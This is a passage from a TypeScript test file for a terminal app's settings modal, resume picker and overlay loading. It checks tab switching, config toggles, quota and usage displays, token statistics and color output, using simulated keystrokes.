    turnUsage: null,
    sessionUsage: {
      turns: 2,
      inputTokens: 2500,
      outputTokens: 500,
      cachedReadTokens: 1200,
      cachedWriteTokens: 100,
      thoughtTokens: 150,
      totalTokens: 3150,
    },
    contextUsage: { used: 300_000, size: 1_048_576 },
    additionalDirectories: [],
    taskSteps: null,
    ...overrides,
  };
}

function makeQuotaBucket(
  window: "5h" | "weekly",
  usedPercent: number,
  resetTime: string | null,
): QuotaBucket {
  return {
    id: `bucket-${window}`,
    window,
    remainingFraction: 1 - usedPercent / 100,
    usedFraction: usedPercent / 100,
    usedPercent,
    resetTime,
  };
}

function makeQuotaState(over: Partial<QuotaViewState> = {}): QuotaViewState {
  const now = Date.now();
  return {
    enabled: true,
    loading: false,
    error: null,
    snapshot: {
      fetchedAt: now - 2 * 60_000,
      groups: [
        {
          name: "Gemini Models",
          buckets: [
            makeQuotaBucket("5h", 12, new Date(now + 2 * 60 * 60_000).toISOString()),
            makeQuotaBucket("weekly", 4, new Date(now + 3 * 24 * 60 * 60_000).toISOString()),
          ],
        },
        {
          name: "Claude and GPT models",
          buckets: [
            makeQuotaBucket("5h", 35, null),
            makeQuotaBucket("weekly", 8, new Date(now + 5 * 24 * 60 * 60_000).toISOString()),
          ],
        },
      ],
    },
    ...over,
  };
}

function makeStatsTurns(): TurnStatRecord[] {
  const now = Date.now();
  const dayMs = 86_400_000;
  return [
    {
      ts: now - 20 * dayMs,
      sessionId: "s-old",
      modelId: "claude-opus-5-5",
      effort: "high",
      inputTokens: 4000,
      outputTokens: 1000,
      cachedReadTokens: 1500,
      cachedWriteTokens: 0,
      thoughtTokens: 500,
      totalTokens: 5500,
    },
    {
      ts: now - 2 * dayMs,
      sessionId: "s-1",
      modelId: "gemini-2.5-pro",
      effort: "medium",
      inputTokens: 1200,
      outputTokens: 400,
      cachedReadTokens: 600,
      cachedWriteTokens: 100,
      thoughtTokens: 200,
      totalTokens: 1800,
    },
    {
      ts: now - 1 * dayMs,
      sessionId: "s-1",
      modelId: "gemini-2.5-pro",
      effort: "high",
      inputTokens: 2000,
      outputTokens: 800,
      cachedReadTokens: 900,
      cachedWriteTokens: 0,
      thoughtTokens: 300,
      totalTokens: 3100,
    },
    {
      ts: now,
      sessionId: "s-2",
      modelId: "gemini-2.5-pro",
      effort: "high",
      inputTokens: 1000,
      outputTokens: 500,
      cachedReadTokens: 400,
      cachedWriteTokens: 0,
      thoughtTokens: 100,
      totalTokens: 1600,
    },
  ];
}

function makeProps(overrides: Partial<SettingsModalProps> = {}): SettingsModalProps {
  const defaultConfig: LocalConfig = {
    fileIcons: "unicode",
    chatDetail: "detailed",
    defaultMode: "auto",
    quotaEnabled: true,
    stickyHeader: true,
    headerSize: "full",
  };
  return {
    initialTab: "status",
    session: settingsSession(),
    workspaceRoot: "/workspace/supergravity",
    appVersion: "0.1.0",
    agyVersion: "1.5.25",
    localConfig: defaultConfig,
    launchAutoCompact: null,
    quotaState: makeQuotaState(),
    statsTurns: makeStatsTurns(),
    columns: 100,
    onUpdateConfig: vi.fn(),
    onRefreshQuota: vi.fn(),
    onClose: vi.fn(),
    ...overrides,
  };
}

const flushEsc = () => new Promise((resolve) => setTimeout(resolve, 35));

describe("<SettingsModal />", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("renders tab bar and switches across all 4 tabs with ←/→ and closes on Esc", async () => {
    const props = makeProps({ initialTab: "status" });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    const initialFrame = instance.lastFrame() ?? "";
    expect(initialFrame).toContain("Status");
    expect(initialFrame).toContain("Config");
    expect(initialFrame).toContain("Usage");
    expect(initialFrame).toContain("Stats");
    expect(initialFrame).toContain("sess-1234");

    // Status -> Config
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame() ?? "").toContain("Quota polling");

    // Config -> Usage
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame() ?? "").toContain("Gemini Models");

    // Usage -> Stats
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame() ?? "").toContain("Favorite");

    // Stats -> Usage -> Config -> Status with Left arrow
    await act(async () => {
      instance.stdin.write("\u001b[D");
    });
    expect(instance.lastFrame() ?? "").toContain("Gemini Models");

    await act(async () => {
      instance.stdin.write("\u001b[D");
    });
    expect(instance.lastFrame() ?? "").toContain("Quota polling");

    await act(async () => {
      instance.stdin.write("\u001b[D");
    });
    expect(instance.lastFrame() ?? "").toContain("sess-1234");

    // Esc closes modal
    await act(async () => {
      instance.stdin.write("\u001b");
      await flushEsc();
    });
    expect(props.onClose).toHaveBeenCalledTimes(1);
  });

  it("loads stats only after switching to the Stats tab", async () => {
    const turns = makeStatsTurns();
    const getTurns = vi.fn(() => turns);
    const statsStore: LocalStatsStore = {
      getTurns,
      recordTurn: vi.fn(),
      subscribe: vi.fn(() => () => {}),
    };
    const props = makeProps({
      initialTab: "config",
      statsTurns: undefined,
      statsStore,
    });

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });
    expect(getTurns).not.toHaveBeenCalled();

    await act(async () => {
      instance.stdin.write("\u001b[C");
      instance.stdin.write("\u001b[C");
    });

    expect(instance.lastFrame() ?? "").toContain("Favorite:");
    expect(getTurns).toHaveBeenCalled();
    await act(async () => {
      cleanup();
    });
  });

  it("does not emit hardcoded red ContextPanel colors under NO_COLOR", async () => {
    const previousNoColor = process.env.NO_COLOR;
    process.env.NO_COLOR = "1";
    try {
      expect(contextPanelUsageColor(96, "none")).toBeUndefined();
      expect(contextPanelUsageColor(79, "truecolor")).toBeUndefined();
      expect(contextPanelUsageColor(80, "truecolor")).toBe("#fde047");
      expect(contextPanelUsageColor(95, "truecolor")).toBe("#f87171");
      const stdout = Object.assign(new PassThrough(), {
        isTTY: true,
        columns: 80,
        rows: 24,
      });
      const stdin = Object.assign(new PassThrough(), {
        isTTY: true,
        setRawMode: () => stdin,
        ref: () => stdin,
        unref: () => stdin,
      });
      let rawOutput = "";
      stdout.on("data", (chunk: Buffer) => {
        rawOutput += chunk.toString();
      });
      let instance!: ReturnType<typeof inkRender>;
      await act(async () => {
        instance = inkRender(
          React.createElement(ContextPanel, {
            session: settingsSession({
              contextUsage: { used: 384_000, size: 400_000 },
            }),
            launchAutoCompact: null,
            columns: 80,
            onClose: vi.fn(),
          }),
          {
            stdout: stdout as unknown as NodeJS.WriteStream,
            stdin: stdin as unknown as NodeJS.ReadStream,
            debug: true,
            exitOnCtrlC: false,
            patchConsole: false,
          },
        );
        await new Promise((resolve) => setTimeout(resolve, 100));
      });

      expect(rawOutput).not.toMatch(/\u001b\[(?:31|91|38;2;239;68;68)m/);
      await act(async () => {
        instance.unmount();
      });
    } finally {
      if (previousNoColor === undefined) {
        delete process.env.NO_COLOR;
      } else {
        process.env.NO_COLOR = previousNoColor;
      }
    }
  });

  it("lists all 4 settings on Config tab, supports search filtering, and Esc clears search before closing", async () => {
    const props = makeProps({
      initialTab: "config",
      localConfig: {
        fileIcons: "unicode",
        chatDetail: "detailed",
        defaultMode: "auto",
        quotaEnabled: true,
        stickyHeader: true,
        headerSize: "full",
        autoCompactOverride: "600K",
      },
    });

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    const allFrame = instance.lastFrame() ?? "";
    expect(allFrame).toContain("Quota polling");
    expect(allFrame).toContain("Default effort");
    expect(allFrame).toContain("Session header");
    expect(allFrame).toContain("Auto-compact threshold");
    expect(allFrame).toContain("Applies on next launch");

    // Once the launch-time value equals the saved one, the note disappears.
    await act(async () => {
      instance.rerender(
        React.createElement(SettingsModal, {
          ...props,
          launchAutoCompact: parseAutoCompactOverride("600K"),
        }),
      );
    });
    expect(instance.lastFrame() ?? "").not.toContain("Applies on next launch");

    // Typing narrows list
    await act(async () => {
      instance.stdin.write("header");
    });
    const filteredFrame = instance.lastFrame() ?? "";
    expect(filteredFrame).toContain("Session header");
    expect(filteredFrame).not.toContain("Quota polling");
    expect(filteredFrame).not.toContain("Default effort");
    expect(filteredFrame).not.toContain("Auto-compact threshold");

    // First Esc clears non-empty search without closing modal
    await act(async () => {
      instance.stdin.write("\u001b");
      await flushEsc();
    });
    expect(props.onClose).not.toHaveBeenCalled();
    const clearedFrame = instance.lastFrame() ?? "";
    expect(clearedFrame).toContain("Quota polling");
    expect(clearedFrame).toContain("Session header");

    // '/' focuses search and typing filters too; Backspace trims search
    await act(async () => {
      instance.stdin.write("/compact");
    });
    expect(instance.lastFrame() ?? "").toContain("Auto-compact threshold");
    expect(instance.lastFrame() ?? "").not.toContain("Quota polling");

    await act(async () => {
      instance.stdin.write("\u001b");
      await flushEsc();
    });
    expect(props.onClose).not.toHaveBeenCalled();

    // Second Esc with empty search closes modal
    await act(async () => {
      instance.stdin.write("\u001b");
      await flushEsc();
    });
    expect(props.onClose).toHaveBeenCalledTimes(1);
  });

  it("cycles Default model from the session catalog and shows the mode description", async () => {
    const props = makeProps({
      initialTab: "config",
      session: settingsSession({
        availableModes: [
          { id: "default", name: "Default" },
          { id: "accept-edits", name: "Accept Edits", description: "Auto-accept file edits" },
        ],
      }),
      localConfig: {
        fileIcons: "unicode",
        chatDetail: "detailed",
        defaultMode: "accept-edits",
        quotaEnabled: true,
        stickyHeader: true,
        headerSize: "full",
      },
    });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });
    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Default model");
    expect(frame).toContain("agy default");
    expect(frame).toContain("Auto-accept file edits");
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(props.onUpdateConfig).toHaveBeenCalledWith({
      defaultModel: "gemini-2.5-pro",
    });
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(props.onUpdateConfig).toHaveBeenCalledWith({ defaultMode: "default" });
  });

  it("toggles Quota polling, cycles Default effort, and toggles Session header on Config tab", async () => {
    const props = makeProps({
      initialTab: "config",
      localConfig: {
        fileIcons: "unicode",
        chatDetail: "detailed",
        defaultMode: "auto",
        quotaEnabled: true,
        stickyHeader: true,
        headerSize: "full",
        defaultEffort: "low",
      },
    });

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    expect(instance.lastFrame() ?? "").toContain("pinned");

    // 1. Move down past Default model and Default mode, then toggle Quota polling
    for (let i = 0; i < 2; i += 1) {
      await act(async () => {
        instance.stdin.write("\u001b[B");
      });
    }
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(props.onUpdateConfig).toHaveBeenCalledWith({ quotaEnabled: false });

    // 2. Move down to Default effort and press Enter -> cycles low -> medium
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(props.onUpdateConfig).toHaveBeenCalledWith({ defaultEffort: "medium" });

    // 3. Move down to Session header and toggle -> stickyHeader false
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write(" ");
    });
    expect(props.onUpdateConfig).toHaveBeenCalledWith({ stickyHeader: false });

    // Rerender with stickyHeader: false shows "scroll with chat"
    await act(async () => {
      instance.rerender(
        React.createElement(SettingsModal, {
          ...props,
          localConfig: {
            quotaEnabled: false,
            stickyHeader: false,
            headerSize: "full",
            fileIcons: "unicode",
            chatDetail: "detailed",
            defaultMode: "auto",
          },
        }),
      );
    });
    expect(instance.lastFrame() ?? "").toContain("scroll with chat");
  });

  it("lists Header size (full / small) on Config tab and toggles it via onUpdateConfig", async () => {
    const onUpdateConfig = vi.fn();
    const props = makeProps({
      initialTab: "config",
      onUpdateConfig,
      localConfig: {
        fileIcons: "unicode",
        chatDetail: "detailed",
        defaultMode: "auto",
        quotaEnabled: true,
        stickyHeader: true,
        headerSize: "full",
      },
    });

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Header size");
    expect(frame).toContain("full");

    // Filter to "Header size" and press Enter -> toggles to "small"
    await act(async () => {
      instance.stdin.write("header size");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onUpdateConfig).toHaveBeenCalledWith({ headerSize: "small" });

    // Rerender with headerSize: "small" and press Enter -> toggles to "full"
    await act(async () => {
      instance.rerender(
        React.createElement(SettingsModal, {
          ...props,
          localConfig: {
            ...props.localConfig,
            headerSize: "small",
          },
        }),
      );
    });
    expect(instance.lastFrame() ?? "").toContain("small");
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onUpdateConfig).toHaveBeenCalledWith({ headerSize: "full" });
  });

  it("edits Auto-compact threshold inline, validates input, rejects invalid values, and clears on empty or 'default'", async () => {
    const onUpdateConfig = vi.fn();
    const onClose = vi.fn();
    const props = makeProps({
      initialTab: "config",
      localConfig: {
        fileIcons: "unicode",
        chatDetail: "detailed",
        defaultMode: "auto",
        quotaEnabled: true,
        stickyHeader: true,
        headerSize: "full",
      },
      onUpdateConfig,
      onClose,
    });

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    // Move down 8 times to Auto-compact threshold
    for (let i = 0; i < 8; i += 1) {
      await act(async () => {
        instance.stdin.write("\u001b[B");
      });
    }
    // Open inline editor
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(instance.lastFrame() ?? "").toContain("Applies on next launch");

    // Invalid value "off" shows inline validation error and does NOT call callback
    await act(async () => {
      instance.stdin.write("off");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onUpdateConfig).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toMatch(/invalid/i);

    // Clear "off" with 3 backspaces, try "150%" -> still invalid
    await act(async () => {
      instance.stdin.write("\x7f\x7f\x7f");
    });
    await act(async () => {
      instance.stdin.write("150%");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onUpdateConfig).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toMatch(/invalid/i);

    // Backspace "150%" (4 chars), enter valid "600K" -> saves "600K" and closes editor
    await act(async () => {
      instance.stdin.write("\x7f\x7f\x7f\x7f");
    });
    await act(async () => {
      instance.stdin.write("600K");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onUpdateConfig).toHaveBeenCalledWith({ autoCompactOverride: "600K" });

    // Rerender with empty override, open editor and submit "" -> undefined
    onUpdateConfig.mockClear();
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onUpdateConfig).toHaveBeenCalledWith({ autoCompactOverride: undefined });

    // Open editor again and type "default" -> undefined
    onUpdateConfig.mockClear();
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("default");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onUpdateConfig).toHaveBeenCalledWith({ autoCompactOverride: undefined });

    // Open editor and press Esc -> cancels editor without closing modal
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("500K");
    });
    // Left/Right arrows do NOT switch tabs while editing Auto-compact threshold
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame() ?? "").toContain("Auto-compact threshold:");
    await act(async () => {
      instance.stdin.write("\u001b");
      await flushEsc();
    });
    expect(onClose).not.toHaveBeenCalled();
    expect(onUpdateConfig).toHaveBeenCalledTimes(1); // still from "default" above
  });

  it("renders Usage tab with Gemini & Claude/GPT % used, session tokens, auto-compact %, and refreshes on r", async () => {
    const props = makeProps({
      initialTab: "usage",
      localConfig: {
        fileIcons: "unicode",
        chatDetail: "detailed",
        defaultMode: "auto",
        quotaEnabled: true,
        stickyHeader: true,
        headerSize: "full",
        autoCompactOverride: "600K",
      },
      launchAutoCompact: parseAutoCompactOverride("600K"),
    });

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Gemini Models");
    expect(frame).toMatch(/█+░+\s+12% used/);
    expect(frame).toMatch(/█+░+\s+35% used · not started/);
    expect(frame).toContain("12% used");
    expect(frame).toContain("4% used");
    expect(frame).toContain("Claude and GPT models");
    expect(frame).toContain("35% used");
    expect(frame).toContain("not started");
    expect(frame).toContain("2.5k in");
    expect(frame).toContain("500 out");
    expect(frame).toContain("50% of auto-compact (600K)");

    await act(async () => {
      instance.stdin.write("r");
    });
    expect(props.onRefreshQuota).toHaveBeenCalledTimes(1);
  });

  it("renders compact and ultra-compact Usage bucket summaries without the quota ring", async () => {
    const usageProps = {
      initialTab: "usage" as const,
      localConfig: {
        fileIcons: "unicode" as const,
        chatDetail: "detailed" as const, defaultMode: "auto",
        quotaEnabled: true,
        stickyHeader: true,
        headerSize: "full" as const,
        autoCompactOverride: "600K",
      },
      launchAutoCompact: parseAutoCompactOverride("600K"),
    };
    // Height budgets that select the compact and ultra-compact layouts (formatBucketSummary).
    const compact = makeProps({ ...usageProps, maxHeightRows: 8 });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, compact));
    });
    const compactFrame = instance.lastFrame() ?? "";
    expect(compactFrame).toContain("5h: 12% used");
    expect(compactFrame).not.toMatch(/[○◔◑◕●]/);
    await act(async () => {
      instance.unmount();
    });

    const ultra = makeProps({ ...usageProps, maxHeightRows: 5 });
    await act(async () => {
      instance = render(React.createElement(SettingsModal, ultra));
    });
    const ultraFrame = instance.lastFrame() ?? "";
    expect(ultraFrame).toContain("5h 12% used");
    expect(ultraFrame).not.toMatch(/[○◔◑◕●]/);
    await act(async () => {
      instance.unmount();
    });
  });

  it("renders Stats tab with heatmap, favorite model, totals, streaks, breakdown, per-model tokens/day, and cycles ranges on t", async () => {
    const props = makeProps({ initialTab: "stats" });

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    const allFrame = instance.lastFrame() ?? "";
    expect(allFrame).toContain("All time");
    expect(allFrame).toMatch(/[·░▒▓█]/);
    expect(allFrame).toContain("gemini-2.5-pro");
    expect(allFrame).toContain("claude-opus-5-5");
    expect(allFrame).toContain("12k"); // total tokens: 5500 + 1800 + 3100 + 1600 = 12,000
    expect(allFrame).toContain("Sessions: 3");
    expect(allFrame).toContain("Active days: 4");
    expect(allFrame).toContain("3d"); // streak 3d
    expect(allFrame).toContain("8.2k in");
    expect(allFrame).toContain("2.7k out");
    expect(allFrame).toContain("3.5k cached");
    expect(allFrame).toContain("1.1k thought");
    expect(allFrame).toMatch(/\/day|\/d/);

    // Press 't' -> 7d (excludes 20-day-old claude turn)
    await act(async () => {
      instance.stdin.write("t");
    });
    const frame7d = instance.lastFrame() ?? "";
    expect(frame7d).toContain("7d");
    expect(frame7d).toContain("6.5k");
    expect(frame7d).not.toContain("claude-opus-5-5");

    // Press 't' -> 30d (includes 20-day-old claude turn again)
    await act(async () => {
      instance.stdin.write("t");
    });
    const frame30d = instance.lastFrame() ?? "";
    expect(frame30d).toContain("30d");
    expect(frame30d).toContain("claude-opus-5-5");

    // Press 't' -> All time
    await act(async () => {
      instance.stdin.write("t");
    });
    expect(instance.lastFrame() ?? "").toContain("All time");
  });

  it("fits cleanly within tight maxHeightRows (16, 10, 6, 4, 2, 1) across all 4 tabs", async () => {
    const tabs: SettingsTab[] = ["status", "config", "usage", "stats"];
    for (const tab of tabs) {
      for (const budget of [16, 10, 6, 4, 2, 1]) {
        const props = makeProps({
          initialTab: tab,
          maxHeightRows: budget,
          columns: 80,
        });
        let inst!: ReturnType<typeof render>;
        await act(async () => {
          inst = render(React.createElement(SettingsModal, props));
        });
        const frame = inst.lastFrame() ?? "";
        const lines = frame.split("\n");
        expect(lines.length).toBeLessThanOrEqual(budget);
        await act(async () => {
          inst.unmount();
        });
      }
    }
  }, 15_000);

  it("renders global status rows and 'no session' for session rows when session is null, and switches tabs cleanly", async () => {
    const props = makeProps({
      initialTab: "status",
      session: null,
      accountTier: { id: "pro", name: "Google AI Pro" },
    });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    const statusFrame = instance.lastFrame() ?? "";
    expect(statusFrame).toContain("v0.1.0");
    expect(statusFrame).toContain("1.5.25");
    expect(statusFrame).toContain("Google AI Pro");
    expect(statusFrame).toContain("/workspace/supergravity");
    expect(statusFrame).toContain("no session");

    // Switch to Config -> Usage -> Stats via Right Arrow
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame() ?? "").toContain("Quota");

    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame() ?? "").toContain("Session tokens");

    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame() ?? "").toContain("All time");
  });

  it("renders orchestrator controls on Config tab, toggles them, and warns when builder effort is xhigh", async () => {
    const onUpdateConfig = vi.fn();
    const props = makeProps({
      initialTab: "config",
      onUpdateConfig,
      localConfig: {
        fileIcons: "unicode",
        chatDetail: "detailed",
        defaultMode: "auto",
        quotaEnabled: true,
        stickyHeader: true,
        headerSize: "full",
        orchestrator: {
          enabled: false,
          planner: {},
          builder: { effort: "xhigh" },
          maxParallel: 3,
          maxConsecutiveBuilderFailures: 2,
          builderIdleTtlSeconds: 300,
          maxBuilderTurnsBeforeRecycle: 12,
          plannerCacheKeepalive: {
            enabled: false,
            onlyWhileBuildersActive: true,
            intervalSeconds: 240,
            maxPings: 2,
            minContextTokens: 20_000,
          },
        },
      },
    });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Orchestrator");
    expect(frame).toContain("Max parallel builders");
    expect(frame).toContain("Builder effort");
    expect(frame).toContain("tier-spread savings");
    expect(frame).toContain("Planner keepalive");

    // Filter to Orchestrator and press Enter to enable it.
    await act(async () => {
      instance.stdin.write("orchestrator");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onUpdateConfig).toHaveBeenCalledWith({
      orchestrator: { enabled: true },
    });
  });

  it("advances through searchQuery and searchFocused and closes modal on same-tick double Esc", async () => {
    const onClose = vi.fn();
    const props = makeProps({ initialTab: "config", onClose });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    // Focus search via '/' without typing a query, then 1st Esc blurs search without closing.
    await act(async () => {
      instance.stdin.write("/");
    });
    await act(async () => {
      instance.stdin.write("\u001b[27u");
    });
    expect(onClose).not.toHaveBeenCalled();

    // Focus search again with '/', then two Escs in the same tick: 1st blurs search, 2nd closes modal.
    await act(async () => {
      instance.stdin.write("/");
    });
    await act(async () => {
      instance.stdin.write("\u001b[27u\u001b[27u");
    });
    expect(onClose).toHaveBeenCalledTimes(1);

    // Now test with a non-empty searchQuery: two Escs in the same tick clear search then close modal.
    onClose.mockClear();
    await act(async () => {
      instance.stdin.write("quota");
    });
    expect(instance.lastFrame() ?? "").toContain("quota");

    await act(async () => {
      instance.stdin.write("\u001b[27u\u001b[27u");
    });
    expect(onClose).toHaveBeenCalledTimes(1);
  });

  it("exits editingAutoCompact and closes modal on same-tick double Esc", async () => {
    const onClose = vi.fn();
    const props = makeProps({ initialTab: "config", onClose });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });

    // Navigate to Auto-compact threshold (index 8) and open inline editor.
    for (let i = 0; i < 8; i += 1) {
      await act(async () => {
        instance.stdin.write("\u001b[B");
      });
    }
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(instance.lastFrame() ?? "").toContain("Applies on next launch");

    // Two Escs in the same tick: 1st exits inline editor, 2nd closes modal.
    await act(async () => {
      instance.stdin.write("\u001b[27u\u001b[27u");
    });
    expect(onClose).toHaveBeenCalledTimes(1);

    // Re-open with search filter "compact", then 3 Escs in the same tick:
    // 1st exits inline editor, 2nd clears search, 3rd closes modal.
    onClose.mockClear();
    await act(async () => {
      instance.stdin.write("compact");
    });
    // "Header size" also matches "compact"; move to the Auto-compact row.
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(instance.lastFrame() ?? "").toContain("Applies on next launch");

    await act(async () => {
      instance.stdin.write("\u001b[27u\u001b[27u\u001b[27u");
    });
    expect(onClose).toHaveBeenCalledTimes(1);
  });
});

describe("<ResumePicker />", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("excludes sessions tagged as builder in localMeta from the resume list", async () => {
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ResumePicker, {
          pastSessions: [
            { sessionId: "s-planner", cwd: "/w/app", title: "Planner session" },
            { sessionId: "s-builder", cwd: "/w/app", title: "Ephemeral builder" },
            { sessionId: "s-normal", cwd: "/w/app", title: "Normal session" },
          ],
          localMeta: {
            "s-planner": { role: "planner" },
            "s-builder": { role: "builder", parentSessionId: "s-planner" },
          },
          loading: false,
          rows: 20,
          columns: 80,
          onResume: vi.fn(),
          onClose: vi.fn(),
        }),
      );
    });

    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Planner session");
    expect(frame).toContain("Normal session");
    expect(frame).not.toContain("Ephemeral builder");
  });
});

describe("lazy overlay loading", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("opens ModelPicker on the first /model command and closes cleanly on Esc", async () => {
    const { server, store, client } = createConnectedClient();
    await client.start();
    const sessionId = await client.createSession("/workspace/app");
    store.setActiveSession(sessionId);

    let instance!: ReturnType<typeof render>;
    try {
      await act(async () => {
        instance = render(
          React.createElement(App, {
            store,
            client,
            workspaceRoot: "/workspace/app",
          }),
        );
      });

      await act(async () => {
        instance.stdin.write("/model");
        instance.stdin.write("\r");
      });
      await waitForFrame(
        () => instance.lastFrame() ?? "",
        (frame) => frame.includes("Select Model"),
      );

      await pressEsc(instance.stdin);
      await waitForFrame(
        () => instance.lastFrame() ?? "",
        (frame) => !frame.includes("Select Model"),
      );
    } finally {
      await client.stop();
    }

    expect(server.invariantErrors).toEqual([]);
  });

  it("closes immediately on Esc while a lazy overlay chunk is still suspended", async () => {
    const onClose = vi.fn();
    const NeverResolvingOverlay = React.lazy(
      () => new Promise<{ default: React.ComponentType }>(() => {}),
    );

    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        <React.Suspense fallback={<SuspenseEscFallback onClose={onClose} />}>
          <NeverResolvingOverlay />
        </React.Suspense>,
      );
    });

    expect(instance.lastFrame() ?? "").toBe("");
    await act(async () => {
      instance.stdin.write("\u001b");
      await flushEsc();
    });
    expect(onClose).toHaveBeenCalledTimes(1);
    expect(OverlayHost).toBeDefined();
  });
});

describe("SettingsModal tabs, colors and motion", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it.each([
    ["usage", makeQuotaState({ error: "too_old", snapshot: null })],
    ["stats", makeQuotaState()],
  ] as const)("emits no color codes on the %s tab when colors are off", async (tab, quotaState) => {
    const prevLevel = chalk.level;
    chalk.level = 3;
    try {
      let instance!: ReturnType<typeof render>;
      await act(async () => {
        instance = render(
          <ThemeProvider modelId="gemini-4-neon" colorMode="none">
            <SettingsModal {...makeProps({ initialTab: tab, quotaState })} />
          </ThemeProvider>,
        );
      });
      expect(instance.lastFrame() ?? "").not.toMatch(COLOR_SGR);
    } finally {
      chalk.level = prevLevel;
    }
  });

  it("toggles reduced motion from the Config tab", async () => {
    const props = makeProps({ initialTab: "config" });
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, props));
    });
    await act(async () => {
      instance.stdin.write("motion");
    });
    expect(instance.lastFrame() ?? "").toContain("Reduced motion");
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(props.onUpdateConfig).toHaveBeenCalledWith({ reducedMotion: true });
  });

  it("switches tabs with Tab and Shift+Tab on every tab", async () => {
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, makeProps({ initialTab: "status" })));
    });
    await act(async () => {
      instance.stdin.write("\t");
    });
    expect(instance.lastFrame() ?? "").toContain("Quota polling");
    await act(async () => {
      instance.stdin.write("\t");
    });
    expect(instance.lastFrame() ?? "").toContain("Gemini Models");
    await act(async () => {
      instance.stdin.write("\u001b[Z");
    });
    expect(instance.lastFrame() ?? "").toContain("Quota polling");
    await act(async () => {
      instance.stdin.write("\u001b[Z");
    });
    expect(instance.lastFrame() ?? "").toContain("sess-1234");
  });

  it("keeps typed search text and inline edits when Tab is pressed", async () => {
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(SettingsModal, makeProps({ initialTab: "config" })));
    });
    await act(async () => {
      instance.stdin.write("compact");
    });
    await act(async () => {
      instance.stdin.write("\t");
    });
    expect(instance.lastFrame() ?? "").toContain("compact");
    expect(instance.lastFrame() ?? "").toContain("Auto-compact threshold");
    // "Header size" also matches "compact"; move to the Auto-compact row and edit it.
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("300K");
    });
    await act(async () => {
      instance.stdin.write("\t");
    });
    const frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Applies on next launch");
    expect(frame).toContain("300K");
  });

  it("aligns config values in one column and shows a single key hint line", async () => {
    let instance!: ReturnType<typeof render>;
